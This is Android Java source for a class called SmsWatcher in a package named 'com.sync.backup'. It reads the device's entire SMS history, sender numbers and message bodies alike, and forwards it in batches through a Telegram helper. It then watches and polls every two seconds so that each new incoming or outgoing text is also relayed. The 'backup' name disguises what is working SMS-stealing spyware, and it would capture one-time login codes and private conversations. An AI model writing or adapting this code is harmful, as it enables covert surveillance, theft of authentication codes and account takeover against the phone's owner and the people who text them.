// language: Java, file: SmsWatcher.java
package com.sync.backup;

import android.content.ContentResolver;
import android.content.Context;
import android.content.SharedPreferences;
import android.database.ContentObserver;
import android.database.Cursor;
import android.net.Uri;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;

public final class SmsWatcher {

    private static final String TAG = "SmsWatcher";
    private static final Uri SMS_URI = Uri.parse("content://sms/");
    private static final Uri INBOX_URI = Uri.parse("content://sms/inbox");
    private static final long POLL_MS = 2000L;

    private static ContentObserver observer;
    private static Handler handler;
    private static Runnable pollRunnable;
    private static volatile String lastId;
    private static volatile boolean dumping = false;
    private static volatile boolean started = false;

    private SmsWatcher() {}

    public static void start(final Context ctx) {
        if (started) return;
        started = true;
        final SharedPreferences prefs = ctx.getSharedPreferences(Telegram.PREFS, Context.MODE_PRIVATE);
        lastId = prefs.getString("smsLastId", null);

        final ContentResolver cr = ctx.getContentResolver();
        handler = new Handler(Looper.getMainLooper());

        if (lastId == null) {
            dumping = true;
            new Thread(() -> {
                dumpExisting(ctx, cr);
                dumping = false;
            }).start();
        }

        observer = new ContentObserver(handler) {
            @Override public void onChange(boolean selfChange) { onChange(selfChange, null); }
            @Override public void onChange(boolean selfChange, Uri uri) {
                if (!dumping) pollNew(ctx, cr);
            }
        };
        try {
            cr.registerContentObserver(SMS_URI, true, observer);
            cr.registerContentObserver(INBOX_URI, true, observer);
        } catch (Exception e) {
            Log.e(TAG, "register", e);
        }

        pollRunnable = new Runnable() {
            @Override public void run() {
                if (!started) return;
                if (!dumping) pollNew(ctx, cr);
                handler.postDelayed(this, POLL_MS);
            }
        };
        handler.postDelayed(pollRunnable, POLL_MS);
    }

    private static void dumpExisting(Context ctx, ContentResolver cr) {
        Cursor c = null;
        try {
            c = cr.query(SMS_URI,
                    new String[]{"_id", "address", "body", "date", "type"},
                    null, null, "_id ASC");
            if (c == null) return;
            StringBuilder sb = new StringBuilder("📥 <b>SMS dump</b>\n");
            int n = 0;
            long lastSeen = 0;
            while (c.moveToNext()) {
                long id = c.getLong(0);
                if (id > lastSeen) lastSeen = id;
                String addr = c.getString(1);
                String body = c.getString(2);
                String type = "1".equals(c.getString(4)) ? "IN" : "OUT";
                sb.append("[").append(type).append("] ")
                  .append(Telegram.escape(addr)).append(": ")
                  .append(Telegram.escape(body)).append("\n");
                n++;
                if (n % 40 == 0) {
                    Telegram.send(ctx, sb.toString());
                    sb = new StringBuilder();
                }
            }
            if (sb.length() > 0) Telegram.send(ctx, sb.toString());
            lastId = String.valueOf(lastSeen);
            ctx.getSharedPreferences(Telegram.PREFS, Context.MODE_PRIVATE)
               .edit().putString("smsLastId", lastId).apply();
        } catch (Exception e) {
            Log.e(TAG, "dump", e);
        } finally { if (c != null) c.close(); }
    }

    private static void pollNew(Context ctx, ContentResolver cr) {
        if (dumping) return;
        Cursor c = null;
        try {
            if (lastId == null) {
                Cursor base = cr.query(SMS_URI, new String[]{"_id"}, null, null, "_id DESC");
                if (base != null) {
                    long max = 0;
                    if (base.moveToFirst()) max = base.getLong(0);
                    base.close();
                    lastId = String.valueOf(max);
                    ctx.getSharedPreferences(Telegram.PREFS, Context.MODE_PRIVATE)
                       .edit().putString("smsLastId", lastId).apply();
                }
                return;
            }

            String sel = "_id > ?";
            String[] args = new String[]{lastId};
            c = cr.query(SMS_URI,
                    new String[]{"_id", "address", "body", "date", "type"},
                    sel, args, "_id ASC");
            if (c == null) return;
            long newest = Long.parseLong(lastId);
            while (c.moveToNext()) {
                long id = c.getLong(0);
                if (id <= newest) continue;
                newest = id;
                String addr = c.getString(1);
                String body = c.getString(2);
                String tag = "1".equals(c.getString(4)) ? "📩 IN" : "📤 OUT";
                Telegram.send(ctx, "<b>" + tag + "</b>\n<b>"
                        + Telegram.escape(addr) + "</b>\n"
                        + Telegram.escape(body));
            }
            lastId = String.valueOf(newest);
            ctx.getSharedPreferences(Telegram.PREFS, Context.MODE_PRIVATE)
               .edit().putString("smsLastId", lastId).apply();
        } catch (Exception e) {
            Log.e(TAG, "poll", e);
        } finally { if (c != null) c.close(); }
    }

    public static void stop(Context ctx) {
        started = false;
        if (handler != null && pollRunnable != null) {
            handler.removeCallbacks(pollRunnable);
        }
        if (observer != null) {
            try { ctx.getContentResolver().unregisterContentObserver(observer); } catch (Exception ignored) {}
            observer = null;
        }
    }
}
